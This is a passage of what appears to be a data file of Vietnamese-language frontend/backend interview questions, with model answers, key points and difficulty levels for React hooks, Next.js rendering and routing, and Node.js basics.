**Lưu ý phỏng vấn:** nên nhắc thêm rằng Virtual DOM không phải lúc nào cũng nhanh hơn thao tác DOM trực tiếp trong mọi trường hợp — lợi ích thực sự nằm ở việc giúp lập trình viên viết code theo hướng khai báo (declarative) mà không cần tự tối ưu DOM thủ công.`,
            keyPoints: [
              'Định nghĩa đúng React là thư viện UI theo hướng component',
              'Giải thích Virtual DOM là object JS đại diện cho DOM thật',
              'Nêu đúng quy trình diffing/reconciliation',
              'Giải thích được vì sao cách này nhanh hơn thao tác DOM trực tiếp',
            ],
              cueKeywords: ['diffing', 'reconciliation', 'declarative'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'props', 'state'],
        questionText: 'Props và state trong React khác nhau như thế nào?',
          answerText: `**Props (properties):**
- Là dữ liệu được truyền **từ component cha xuống component con**.
- **Chỉ đọc (read-only)** — component con không được phép tự ý thay đổi props nhận vào.
- Giúp component con hiển thị/hoạt động dựa theo dữ liệu do bên ngoài cung cấp, tăng khả năng tái sử dụng.

**State:**
- Là dữ liệu **nội bộ**, do chính component đó quản lý và có thể tự thay đổi (thường qua \`useState\`, \`useReducer\`).
- Khi state thay đổi, React sẽ **tự động re-render** lại component đó (và các component con của nó) để phản ánh dữ liệu mới.

**Bảng so sánh nhanh:**

| Đặc điểm | Props | State |
|---|---|---|
| Nguồn dữ liệu | Từ component cha | Nội bộ component |
| Có thể thay đổi bởi chính component? | Không | Có |
| Gây re-render khi đổi? | Có (khi cha re-render hoặc props đổi) | Có |

**Ví dụ:**
\`\`\`jsx
function Counter({ initialValue }) { // initialValue là props
  const [count, setCount] = useState(initialValue); // count là state
  return <button onClick={() => setCount(count + 1)}>{count}</button>;
}
\`\`\`

**Lưu ý:** một pattern rất phổ biến là state của component cha được truyền xuống làm props cho component con — đây chính là nguyên lý "data flows down" (luồng dữ liệu một chiều) của React.`,
            keyPoints: [
              'Giải thích đúng props là dữ liệu từ cha truyền xuống, chỉ đọc',
              'Giải thích đúng state là dữ liệu nội bộ, có thể thay đổi',
              'Nhắc đến việc thay đổi state gây re-render',
              'Có ví dụ code minh họa cả hai khái niệm',
            ],
              cueKeywords: ['read-only', 'nội bộ component', 're-render'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'hooks', 'useState'],
        questionText: 'useState hoạt động như thế nào trong React?',
          answerText: `**Chức năng:**

\`useState\` là một React Hook cho phép component dạng function (function component) có thể lưu trữ và quản lý state nội bộ — điều mà trước khi có Hooks (trước React 16.8) chỉ class component mới làm được.

**Cách dùng:**
\`\`\`jsx
const [count, setCount] = useState(0);
\`\`\`
- \`count\`: giá trị state hiện tại.
- \`setCount\`: hàm dùng để cập nhật state — gọi hàm này sẽ khiến React lên lịch render lại component.
- \`0\`: giá trị khởi tạo ban đầu (chỉ được dùng ở lần render đầu tiên).

**Những điểm quan trọng cần nhớ:**
- Việc gọi \`setCount\` **không** thay đổi \`count\` ngay lập tức trong lần render hiện tại — nó chỉ lên lịch một lần re-render mới với giá trị cập nhật.
- Nếu giá trị mới phụ thuộc vào giá trị cũ, nên dùng dạng hàm để đảm bảo chính xác khi có nhiều lần cập nhật liên tiếp: \`setCount(prev => prev + 1)\` thay vì \`setCount(count + 1)\`.
- Không được gọi \`useState\` (hay bất kỳ Hook nào) bên trong điều kiện, vòng lặp — Hooks phải được gọi theo đúng thứ tự cố định ở mọi lần render (Rules of Hooks).

**Ví dụ hay bị hỏi:** vì sao 3 lần gọi \`setCount(count + 1)\` liên tiếp trong cùng một hàm chỉ tăng lên 1 chứ không phải 3 — do cả 3 lần đều đọc cùng giá trị \`count\` cũ của lần render đó (đây là lúc nên dùng dạng hàm \`prev => prev + 1\`).`,
            keyPoints: [
              'Giải thích đúng chức năng của useState (lưu state trong function component)',
              'Giải thích được setCount không cập nhật ngay lập tức mà lên lịch re-render',
              'Nhắc đến dạng hàm setCount(prev => ...) khi cập nhật dựa trên giá trị cũ',
              'Biết Rules of Hooks (không gọi trong điều kiện/vòng lặp)',
            ],
              cueKeywords: ['lên lịch re-render', 'functional update', 'Rules of Hooks'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'hooks', 'useEffect'],
        questionText: 'useEffect dùng để làm gì? Dependency array hoạt động như thế nào?',
          answerText: `**Chức năng:**

\`useEffect\` dùng để thực hiện các "side effect" (tác vụ phụ nằm ngoài việc render UI thuần túy) trong function component — ví dụ: gọi API, đăng ký/hủy đăng ký sự kiện, cập nhật \`document.title\`, thao tác trực tiếp lên DOM.

**Cú pháp:**
\`\`\`jsx
useEffect(() => {
  // code side effect chạy ở đây
  return () => {
    // cleanup — chạy trước khi effect chạy lại lần sau, hoặc khi unmount
  };
}, [dependency1, dependency2]); // dependency array
\`\`\`

**Dependency array quyết định effect chạy khi nào:**
- **Không truyền mảng:** effect chạy lại sau **mỗi lần render**.
- **Mảng rỗng \`[]\`:** effect chỉ chạy **một lần duy nhất** sau lần render đầu tiên (giống \`componentDidMount\`).
- **Mảng có giá trị \`[a, b]\`:** effect chạy lại mỗi khi \`a\` hoặc \`b\` thay đổi giá trị (so sánh bằng \`Object.is\`).

**Hàm cleanup:** nếu effect có đăng ký gì đó (event listener, interval, subscription), nên return một hàm cleanup để hủy đăng ký — tránh memory leak, đặc biệt quan trọng khi component unmount.

**Lỗi thường gặp:** quên khai báo đầy đủ dependency (ESLint có rule \`react-hooks/exhaustive-deps\` để cảnh báo) — dẫn đến effect dùng giá trị "cũ" (stale closure) thay vì giá trị mới nhất.`,
            keyPoints: [
              'Giải thích đúng useEffect dùng cho side effect',
              'Giải thích đúng 3 trường hợp của dependency array',
              'Nhắc đến hàm cleanup và mục đích tránh memory leak',
              'Biết vấn đề stale closure khi thiếu dependency',
            ],
              cueKeywords: ['side effect', 'dependency array', 'cleanup function'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'list', 'key'],
        questionText: 'Vì sao React yêu cầu thuộc tính "key" khi render một danh sách?',
          answerText: `**Vấn đề:**

Khi render một mảng phần tử bằng \`.map()\`, React cần một cách để "nhận diện" từng phần tử qua các lần render khác nhau — từ đó biết phần tử nào mới được thêm, phần tử nào bị xóa, phần tử nào chỉ đổi vị trí, để cập nhật DOM một cách hiệu quả nhất thay vì render lại toàn bộ danh sách.

**key giải quyết vấn đề này:**
- \`key\` là một giá trị định danh duy nhất cho mỗi phần tử trong danh sách, giúp thuật toán diffing của React so khớp chính xác phần tử giữa các lần render.

**Vì sao KHÔNG nên dùng index của mảng làm key** (lỗi rất phổ biến):
\`\`\`jsx
{items.map((item, index) => <Item key={index} {...item} />)}
\`\`\`
- Nếu danh sách có thể thay đổi thứ tự, thêm/xóa phần tử ở giữa, dùng index sẽ khiến React so khớp sai phần tử — dẫn đến bug hiển thị sai dữ liệu, mất state nội bộ (ví dụ giá trị đang gõ trong input) của các item khác trong danh sách.

**Cách làm đúng:** dùng một giá trị định danh **ổn định và duy nhất** thực sự thuộc về dữ liệu đó — ví dụ \`item.id\` lấy từ database, không phải index tạm thời sinh ra lúc render.`,
            keyPoints: [
              'Giải thích key giúp React so khớp phần tử chính xác qua các lần render',
              'Giải thích vì sao dùng index làm key gây bug khi danh sách thay đổi',
              'Đưa ra ví dụ cụ thể về hậu quả (mất state, hiển thị sai)',
              'Nêu cách làm đúng: dùng id ổn định của dữ liệu',
            ],
              cueKeywords: ['diffing', 'định danh duy nhất', 'tránh dùng index'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'controlled_component', 'form'],
        questionText: 'Controlled component và uncontrolled component trong React khác nhau như thế nào?',
          answerText: `**Controlled component:**

Giá trị của input (form element) được điều khiển hoàn toàn bởi React state — giá trị hiển thị luôn lấy từ state (\`value={state}\`), và mỗi lần người dùng gõ sẽ gọi \`onChange\` để cập nhật state đó.

\`\`\`jsx
function ControlledInput() {
  const [value, setValue] = useState('');
  return <input value={value} onChange={e => setValue(e.target.value)} />;
}
\`\`\`
- React "kiểm soát" (control) giá trị input tại mọi thời điểm — dễ validate, dễ format dữ liệu theo thời gian thực, dễ đồng bộ với các phần khác của UI.

**Uncontrolled component:**

Input tự quản lý giá trị của chính nó trong DOM (giống HTML form truyền thống), React chỉ đọc giá trị khi cần (thường qua \`ref\`) thay vì theo dõi từng lần gõ.

\`\`\`jsx
function UncontrolledInput() {
  const inputRef = useRef(null);
  const handleSubmit = () => console.log(inputRef.current.value);
  return <input ref={inputRef} defaultValue="" />;
}
\`\`\`

**So sánh khi nào nên dùng:**
- **Controlled:** phù hợp khi cần validate ngay khi gõ, disable nút submit theo điều kiện, hoặc giá trị input ảnh hưởng tới phần khác của UI ngay lập tức.
- **Uncontrolled:** đơn giản hơn, phù hợp cho form đơn giản chỉ cần lấy giá trị lúc submit, hoặc khi tích hợp với thư viện DOM bên ngoài không phải React.`,
            keyPoints: [
              'Giải thích đúng controlled component: value lấy từ state, cập nhật qua onChange',
              'Giải thích đúng uncontrolled component: input tự quản lý giá trị, đọc qua ref',
              'Có ví dụ code cho cả hai loại',
              'Nêu được khi nào nên chọn loại nào',
            ],
              cueKeywords: ['value/onChange', 'ref', 'validate real-time'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'lifting_state_up'],
        questionText: '"Lifting state up" trong React nghĩa là gì?',
          answerText: `**Vấn đề cần giải quyết:**

Khi hai (hoặc nhiều) component con cần chia sẻ và đồng bộ cùng một dữ liệu, nhưng mỗi component lại tự giữ state riêng của mình, dữ liệu giữa chúng sẽ dễ bị "lệch" nhau (out of sync).

**Giải pháp — Lifting state up:**

Thay vì để mỗi component con tự giữ state riêng, ta chuyển (lift) state đó lên component cha gần nhất chứa cả hai component con, rồi truyền dữ liệu xuống qua **props**, và truyền hàm cập nhật xuống để component con có thể báo lại cho cha khi cần thay đổi.

**Ví dụ minh họa:**
\`\`\`jsx
function Parent() {
  const [temperature, setTemperature] = useState(20);
  return (
    <>
      <CelsiusInput value={temperature} onChange={setTemperature} />
      <FahrenheitDisplay value={temperature} />
    </>
  );
}
\`\`\`
Ở đây, \`temperature\` không còn nằm trong \`CelsiusInput\` nữa mà được "nâng" lên \`Parent\` — cả hai component con giờ đều đọc từ **cùng một nguồn dữ liệu duy nhất** (single source of truth).

**Liên hệ:** đây chính là nền tảng cho nguyên lý "data flows down, actions flow up" — dữ liệu luôn truyền một chiều từ trên xuống, còn hành động thay đổi dữ liệu được truyền ngược lên qua callback function.`,
            keyPoints: [
              'Nêu đúng vấn đề: nhiều component con cần chia sẻ cùng dữ liệu',
              'Giải thích giải pháp là chuyển state lên component cha chung',
              'Có ví dụ minh họa cụ thể với props và callback',
              'Liên hệ được với nguyên lý single source of truth',
            ],
              cueKeywords: ['single source of truth', 'data flows down', 'component cha chung'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'context_api', 'prop_drilling'],
        questionText: 'Context API trong React giải quyết vấn đề gì (prop drilling)?',
          answerText: `**Prop drilling là gì:**

Là tình huống một dữ liệu (ví dụ: thông tin user đăng nhập, theme dark/light) cần được truyền qua **nhiều tầng component trung gian** chỉ để tới được component con sâu bên trong cần dùng nó — dù các component trung gian đó không thực sự cần dữ liệu này, chúng vẫn phải nhận props rồi truyền tiếp xuống.

\`\`\`
App → Layout → Sidebar → UserMenu → Avatar (thực sự cần "user")
\`\`\`
Các component Layout, Sidebar, UserMenu đều phải nhận và truyền tiếp props \`user\` dù không dùng tới nó — gây code cồng kềnh, khó bảo trì khi cấu trúc thay đổi.

**Context API giải quyết bằng cách:**
1. Tạo một Context bằng \`createContext()\`.
2. Bọc phần cây component cần chia sẻ dữ liệu bằng \`<MyContext.Provider value={...}>\`.
3. Bất kỳ component con nào bên trong (dù sâu bao nhiêu tầng) đều có thể đọc trực tiếp giá trị đó bằng \`useContext(MyContext)\` mà **không cần** các tầng trung gian truyền props hộ.

**Lưu ý khi dùng:**
- Context phù hợp cho dữ liệu mang tính "toàn cục" trong một phạm vi nhất định (theme, user session, ngôn ngữ) — không nên lạm dụng cho mọi loại state, vì khi giá trị Context thay đổi, tất cả component đang dùng \`useContext\` đó sẽ re-render.
- Với state phức tạp, thay đổi nhiều/thường xuyên trên diện rộng, thường kết hợp Context với \`useReducer\`, hoặc cân nhắc dùng thư viện quản lý state chuyên dụng.`,
            keyPoints: [
              'Giải thích đúng khái niệm prop drilling và hệ quả của nó',
              'Giải thích Context API cho phép component con đọc trực tiếp không qua props trung gian',
              'Nêu đúng quy trình: createContext → Provider → useContext',
              'Nhắc đến lưu ý về re-render khi lạm dụng Context',
            ],
              cueKeywords: ['prop drilling', 'Provider/useContext', 're-render toàn bộ'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'useMemo', 'useCallback', 'performance'],
        questionText: 'useMemo và useCallback dùng khi nào? Khác nhau ra sao?',
          answerText: `**Điểm chung:** cả hai đều là Hook dùng để **tối ưu hiệu năng** bằng cách "ghi nhớ" (memoize) kết quả giữa các lần render, tránh tính toán lại hoặc tạo mới không cần thiết khi các dependency không đổi.

**useMemo:** ghi nhớ **giá trị** trả về của một phép tính tốn kém.
\`\`\`jsx
const sortedList = useMemo(() => {
  return expensiveSort(items); // chỉ chạy lại khi items đổi
}, [items]);
\`\`\`

**useCallback:** ghi nhớ chính **bản thân function** đó (tránh tạo ra function mới ở mỗi lần render).
\`\`\`jsx
const handleClick = useCallback(() => {
  doSomething(id);
}, [id]); // chỉ tạo function mới khi id đổi
\`\`\`
Thực chất \`useCallback(fn, deps)\` tương đương \`useMemo(() => fn, deps)\` — chỉ là API tiện dụng hơn cho trường hợp cần ghi nhớ function.

**Khi nào thực sự cần dùng:**
- \`useMemo\`: khi phép tính bên trong thực sự tốn kém (lọc/sắp xếp mảng lớn, tính toán phức tạp) — không nên dùng tràn lan cho mọi phép tính đơn giản vì bản thân useMemo cũng có chi phí.
- \`useCallback\`: quan trọng nhất khi function đó được truyền xuống làm props cho component con đã được bọc \`React.memo\` — nếu không dùng useCallback, function mới được tạo mỗi lần render sẽ khiến \`React.memo\` mất tác dụng (vì props "khác nhau" ở mỗi lần so sánh).

**Lưu ý:** đừng lạm dụng — dùng useMemo/useCallback cho mọi thứ có thể khiến code phức tạp hơn mà không mang lại lợi ích hiệu năng đáng kể, đặc biệt với component đơn giản.`,
            keyPoints: [
              'Giải thích đúng useMemo ghi nhớ giá trị, useCallback ghi nhớ function',
              'Có ví dụ code minh họa cho cả hai',
              'Giải thích mối liên hệ giữa useCallback và React.memo',
              'Nhắc đến lưu ý không nên lạm dụng vì bản thân các hook này cũng có chi phí',
            ],
              cueKeywords: ['memoize', 'React.memo', 'tránh tính toán lại'],
                defaultTimeLimit: 120,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'react',
      tags: ['react', 'React.memo', 'performance'],
        questionText: 'React.memo dùng để làm gì? Khi nào nên dùng?',
          answerText: `**Chức năng:**

\`React.memo\` là một Higher-Order Component (HOC) dùng để "ghi nhớ" kết quả render của một component — nếu props truyền vào không đổi (so sánh nông — shallow compare) so với lần render trước, React sẽ **bỏ qua việc render lại** component đó và tái sử dụng kết quả đã render trước đó.

**Cách dùng:**
\`\`\`jsx
const UserCard = React.memo(function UserCard({ name, avatar }) {
  console.log('UserCard render');
  return <div>{name}</div>;
});
\`\`\`
Nếu component cha re-render nhưng props \`name\`, \`avatar\` truyền xuống \`UserCard\` không đổi, \`UserCard\` sẽ không render lại.

**Lưu ý quan trọng — so sánh nông (shallow comparison):**
- \`React.memo\` chỉ so sánh props ở **mức bề mặt** (reference equality cho object/array/function). Nếu props là object/array/function được tạo mới ở mỗi lần render của component cha (dù nội dung giống hệt), \`React.memo\` vẫn coi là "khác nhau" và vẫn render lại — đây là lý do cần kết hợp với \`useMemo\`/\`useCallback\` ở component cha khi truyền props dạng object/function xuống.

**Khi nào nên dùng:**
- Component render tốn kém (nhiều phép tính, cây con phức tạp) và thường nhận cùng một props qua nhiều lần render của cha.
- Component nằm trong danh sách lớn, render lại thường xuyên do component cha re-render vì lý do khác không liên quan.

**Khi nào KHÔNG cần dùng:** component đơn giản, chi phí render thấp — dùng React.memo không cần thiết còn tốn thêm chi phí so sánh props ở mỗi lần render.`,
            keyPoints: [
              'Giải thích đúng React.memo bỏ qua render nếu props không đổi',
              'Giải thích shallow comparison và hệ quả với object/array/function props',
              'Nêu được mối liên hệ cần kết hợp useMemo/useCallback',
              'Nêu được khi nào nên và không nên dùng React.memo',
            ],
              cueKeywords: ['shallow compare', 'HOC', 'tránh render lại'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },

// ---------- NEXT.JS (6 câu) ----------
{
  type: 'technical',
    topic: 'nextjs',
      tags: ['nextjs', 'react', 'framework'],
        questionText: 'Next.js khác gì so với React thuần (ví dụ Create React App)?',
          answerText: `**React thuần là gì:** React chỉ là một thư viện để xây dựng UI (view layer) — nó không tự có sẵn routing, không tự hỗ trợ render phía server, không tự có cấu trúc dự án chuẩn. Muốn có các tính năng đó, cần tự cài thêm và cấu hình (React Router, Webpack, v.v.).

**Next.js là gì:** Next.js là một **framework** xây dựng bên trên React, cung cấp sẵn rất nhiều tính năng "ra lò là dùng được":

- **File-based routing:** chỉ cần tạo file/folder trong thư mục \`app\` (hoặc \`pages\`) là tự động có route tương ứng, không cần cấu hình router thủ công.
- **Nhiều chiến lược render:** hỗ trợ sẵn Server-Side Rendering (SSR), Static Site Generation (SSG), Incremental Static Regeneration (ISR) — trong khi React thuần (CRA) chỉ render phía client (CSR).
- **API Routes:** viết được backend API ngay trong cùng dự án, không cần dựng server riêng.
- **Tối ưu sẵn:** tự động tối ưu hình ảnh (\`next/image\`), tối ưu font, code-splitting theo route, tối ưu SEO dễ dàng hơn nhờ render phía server.

**Tóm lại:** React là "nguyên liệu" để xây UI, còn Next.js là "bộ khung" đầy đủ giúp xây dựng một ứng dụng web hoàn chỉnh nhanh hơn, tối ưu hơn ngay từ đầu — đặc biệt phù hợp cho các dự án cần SEO tốt hoặc cần cả frontend lẫn backend trong cùng một codebase.`,
            keyPoints: [
              'Giải thích đúng React chỉ là thư viện UI, Next.js là framework đầy đủ',
              'Nêu được tính năng file-based routing',
              'Nêu được các chiến lược render SSR/SSG/ISR mà React thuần không có sẵn',
              'Nhắc đến API Routes và các tối ưu sẵn có (image, font, SEO)',
            ],
              cueKeywords: ['framework vs library', 'file-based routing', 'SSR có sẵn'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'nextjs',
      tags: ['nextjs', 'app_router', 'pages_router'],
        questionText: 'App Router khác Pages Router trong Next.js như thế nào?',
          answerText: `**Pages Router (cách truyền thống, thư mục \`pages/\`):**
- Mỗi file trong \`pages/\` là một route, mọi component mặc định đều là **Client Component** (render và chạy JavaScript ở trình duyệt).
- Lấy dữ liệu qua các hàm đặc biệt: \`getServerSideProps\`, \`getStaticProps\`, \`getStaticPaths\`.
- Layout dùng chung phải tự implement thủ công qua \`_app.tsx\`.

**App Router (cách mới, thư mục \`app/\`, từ Next.js 13+):**
- Dựa trên **React Server Components** — mặc định mọi component đều là **Server Component** (render phía server, không gửi JS thừa xuống client), trừ khi khai báo rõ \`'use client'\` ở đầu file.
- Data fetching đơn giản hơn: gọi thẳng \`async/await\` ngay trong component (kể cả component là \`async function\`), không cần các hàm đặc biệt riêng.
- Hỗ trợ **Layout lồng nhau (nested layouts)** tự nhiên qua file \`layout.tsx\` ở từng cấp thư mục — layout cha không bị re-render khi chuyển route giữa các trang con.
- Có sẵn quy ước file đặc biệt: \`loading.tsx\` (trạng thái loading), \`error.tsx\` (xử lý lỗi), \`not-found.tsx\`.
- Hỗ trợ Route Groups (thư mục trong ngoặc đơn như \`(auth)\`) để tổ chức route mà không ảnh hưởng tới URL thực tế.

**Vì sao chuyển sang App Router:** giảm lượng JavaScript gửi xuống client (nhờ Server Component), data fetching trực quan hơn, layout linh hoạt hơn — đây là hướng phát triển chính thức mà Next.js khuyến nghị cho dự án mới.`,
            keyPoints: [
              'Phân biệt đúng thư mục pages/ và app/',
              'Nêu đúng App Router mặc định dùng Server Component',
              'Giải thích data fetching đơn giản hơn trong App Router (async/await trực tiếp)',
              'Nhắc đến nested layouts và các file quy ước (loading/error)',
            ],
              cueKeywords: ['Server Component mặc định', 'nested layouts', 'app/ vs pages/'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'nextjs',
      tags: ['nextjs', 'ssr', 'ssg', 'isr'],
        questionText: 'SSR, SSG và ISR là gì? Khi nào nên dùng loại nào?',
          answerText: `**SSR — Server-Side Rendering:**
- HTML được render **mới hoàn toàn trên server ở mỗi request**, sau đó trả về cho trình duyệt.
- Phù hợp với trang có dữ liệu thay đổi liên tục theo từng user hoặc cần dữ liệu real-time (ví dụ: dashboard cá nhân, trang cần dữ liệu mới nhất mỗi lần load).
- Đánh đổi: chậm hơn vì phải chờ server xử lý ở mỗi lượt truy cập.

**SSG — Static Site Generation:**
- HTML được render sẵn **một lần duy nhất tại thời điểm build** (build time), sau đó được lưu thành file tĩnh và phục vụ qua CDN.
- Rất nhanh (không cần server xử lý gì ở runtime) — phù hợp cho nội dung ít thay đổi: trang landing page, blog, tài liệu.
- Đánh đổi: nếu dữ liệu thay đổi, phải build lại toàn bộ trang mới cập nhật được.

**ISR — Incremental Static Regeneration:**
- Kết hợp ưu điểm của cả hai: trang vẫn được phục vụ dạng tĩnh (nhanh như SSG), nhưng có thể **tự động regenerate lại theo chu kỳ** (khai báo qua \`revalidate\`) mà không cần build lại toàn bộ dự án.
- Phù hợp cho nội dung thay đổi không quá thường xuyên nhưng vẫn cần cập nhật định kỳ (ví dụ: trang sản phẩm, tin tức cập nhật vài phút/giờ một lần).

**Bảng tóm tắt lựa chọn:**

| Loại dữ liệu | Nên dùng |
|---|---|
| Thay đổi theo từng user, real-time | SSR |
| Gần như không đổi | SSG |
| Thay đổi định kỳ, không cần real-time | ISR |`,
            keyPoints: [
              'Giải thích đúng SSR render mỗi request',
              'Giải thích đúng SSG render một lần lúc build',
              'Giải thích đúng ISR regenerate định kỳ mà không cần build lại toàn bộ',
              'Đưa ra được ví dụ tình huống thực tế nên dùng loại nào',
            ],
              cueKeywords: ['build time vs request time', 'revalidate', 'CDN'],
                defaultTimeLimit: 120,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'nextjs',
      tags: ['nextjs', 'server_component', 'client_component'],
        questionText: 'Server Component và Client Component trong Next.js khác nhau như thế nào?',
          answerText: `**Server Component (mặc định trong App Router):**
- Được render **hoàn toàn trên server**, kết quả HTML gửi xuống trình duyệt; mã JavaScript của component đó **không** được gửi xuống client.
- Có thể trực tiếp \`async/await\` để fetch dữ liệu, truy cập trực tiếp file system, database, biến môi trường bí mật (secret) mà không lo lộ ra client.
- **Không** thể dùng: state (\`useState\`), lifecycle effect (\`useEffect\`), event handler (\`onClick\`...), hay bất kỳ API nào chỉ tồn tại trên trình duyệt (như \`localStorage\`, \`window\`).

**Client Component (khai báo bằng \`'use client'\` ở đầu file):**
- Được render ở client (và có thể render lần đầu ở server rồi "hydrate" ở client), gửi kèm JavaScript xuống trình duyệt để component có thể tương tác.
- Dùng được toàn bộ tính năng tương tác: state, effect, event handler, các Hook của React, API của trình duyệt.

**Vì sao cần phân biệt:**
- Giảm lượng JavaScript gửi xuống client → tải trang nhanh hơn, đặc biệt quan trọng cho các phần UI tĩnh (không cần tương tác).
- Giữ được thông tin nhạy cảm (API key, logic truy vấn database) ở phía server, không lộ ra bundle JavaScript của client.

**Nguyên tắc thực hành:** mặc định viết Server Component, chỉ thêm \`'use client'\` cho những component **thực sự cần tương tác** (form, button có onClick, component dùng useState/useEffect) — và nên đặt \`'use client'\` ở component càng "lá" (càng sâu, càng nhỏ) càng tốt để giảm tối đa phần cây phải chuyển thành Client Component.`,
            keyPoints: [
              'Giải thích đúng Server Component render trên server, không gửi JS xuống client',
              'Giải thích đúng Client Component cần "use client", dùng được state/event',
              'Nêu được lý do phân biệt (giảm JS, giữ secret an toàn)',
              'Biết nguyên tắc thực hành: đặt use client ở component lá, càng nhỏ càng tốt',
            ],
              cueKeywords: ["'use client'", 'hydrate', 'giảm bundle JS'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'nextjs',
      tags: ['nextjs', 'api_routes', 'backend'],
        questionText: 'API Routes trong Next.js hoạt động như thế nào?',
          answerText: `**Định nghĩa:**

API Routes cho phép xây dựng backend API ngay bên trong cùng một dự án Next.js, không cần dựng một server Express/Node riêng biệt — rất phù hợp cho các ứng dụng full-stack quy mô vừa và nhỏ.

**Cách hoạt động (App Router):**

Tạo file \`route.ts\` bên trong thư mục \`app/api/...\`, mỗi file export ra các hàm tương ứng với HTTP method:

\`\`\`typescript
// app/api/users/route.ts
export async function GET(request: Request) {
  const users = await db.user.findMany();
  return Response.json(users);
}

export async function POST(request: Request) {
  const body = await request.json();
  const newUser = await db.user.create({ data: body });
  return Response.json(newUser, { status: 201 });
}
\`\`\`
- Đường dẫn file quyết định endpoint: \`app/api/users/route.ts\` → \`GET/POST /api/users\`.
- Có thể tạo route động: \`app/api/users/[id]/route.ts\` → \`/api/users/123\`.

**Ưu điểm:**
- Cùng codebase, cùng deploy với frontend — không cần quản lý hai dự án riêng.
- Dễ chia sẻ code (type, hàm tiện ích) giữa frontend và backend.
- Phù hợp để xử lý logic cần giữ bí mật (gọi tới database, gọi API bên thứ ba có API key) mà không lộ ra phía client.

**Khi nào nên tách backend riêng:** khi backend cần scale độc lập với frontend, cần ngôn ngữ/runtime khác, hoặc đội backend/frontend làm việc hoàn toàn tách biệt.`,
            keyPoints: [
              'Giải thích đúng API Routes cho phép viết backend trong cùng dự án Next.js',
              'Nêu đúng quy ước file route.ts và cách export theo HTTP method',
              'Có ví dụ code minh họa GET/POST cụ thể',
              'Nêu được ưu điểm và khi nào nên tách backend riêng',
            ],
              cueKeywords: ['route.ts', 'file-based endpoint', 'full-stack cùng codebase'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'nextjs',
      tags: ['nextjs', 'middleware'],
        questionText: 'Middleware trong Next.js dùng để làm gì?',
          answerText: `**Định nghĩa:**

Middleware trong Next.js là đoạn code chạy **trước khi một request được xử lý hoàn tất** (trước khi tới route/page đích) — cho phép kiểm tra, chỉnh sửa, hoặc chặn request ngay tại "cửa vào" của ứng dụng.

**Cách khai báo:** tạo file \`middleware.ts\` ở thư mục gốc dự án:

\`\`\`typescript
import { NextResponse } from 'next/server';

export function middleware(request) {
  const isLoggedIn = request.cookies.has('session');
  if (!isLoggedIn && request.nextUrl.pathname.startsWith('/dashboard')) {
    return NextResponse.redirect(new URL('/login', request.url));
  }
  return NextResponse.next(); // cho phép request đi tiếp
}

export const config = {
  matcher: ['/dashboard/:path*'], // chỉ áp dụng cho các route khớp pattern này
};
\`\`\`

**Các ứng dụng phổ biến:**
- **Bảo vệ route (authentication guard):** kiểm tra người dùng đã đăng nhập chưa trước khi cho vào các trang yêu cầu đăng nhập.
- **Redirect có điều kiện:** ví dụ chuyển hướng theo ngôn ngữ, theo A/B testing.
- **Đọc/ghi cookie, header** trước khi request tới route đích.
- **Rate limiting** cơ bản, chặn bot ở tầng edge trước khi tới logic chính.

**Lưu ý:** Middleware chạy ở **Edge Runtime** (môi trường giới hạn hơn Node.js đầy đủ) — không dùng được một số API/thư viện Node.js thông thường (ví dụ không truy cập trực tiếp file system hay dùng được mọi package npm).`,
            keyPoints: [
              'Giải thích đúng middleware chạy trước khi request tới route đích',
              'Có ví dụ code minh họa cụ thể (ví dụ auth guard)',
              'Nêu được các ứng dụng phổ biến (bảo vệ route, redirect, rate limiting)',
              'Biết middleware chạy ở Edge Runtime với giới hạn riêng',
            ],
              cueKeywords: ['auth guard', 'Edge Runtime', 'redirect có điều kiện'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },

// ---------- NODE.JS / BACKEND (8 câu) ----------
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['nodejs', 'basics'],
        questionText: 'Node.js là gì? Vì sao JavaScript có thể chạy được ở phía backend?',
          answerText: `**Định nghĩa:**

Node.js là một môi trường thực thi (runtime environment) cho phép chạy code JavaScript **bên ngoài trình duyệt** — thường dùng để xây dựng backend server, công cụ dòng lệnh (CLI), script tự động hóa.

**Vì sao chạy được:**
- Node.js được xây dựng dựa trên **V8 Engine** (cùng engine JavaScript mà Google Chrome dùng để chạy JS trong trình duyệt).
- Ngoài V8, Node.js bổ sung thêm các API cấp thấp mà trình duyệt không có nhưng backend cần: đọc/ghi file (\`fs\`), giao tiếp mạng (\`net\`, \`http\`), tương tác hệ điều hành (\`os\`, \`process\`).
- Nhờ đó, cùng một ngôn ngữ JavaScript (và với TypeScript) có thể dùng cho cả frontend lẫn backend — giảm chi phí chuyển ngữ cảnh (context switching) cho lập trình viên, dễ chia sẻ code/type giữa hai phía.

**Đặc điểm nổi bật:**
- **Single-threaded** nhưng xử lý I/O theo mô hình **non-blocking, event-driven** (dựa trên Event Loop) — giúp xử lý được nhiều kết nối đồng thời mà không cần tạo nhiều thread nặng nề như một số ngôn ngữ khác.
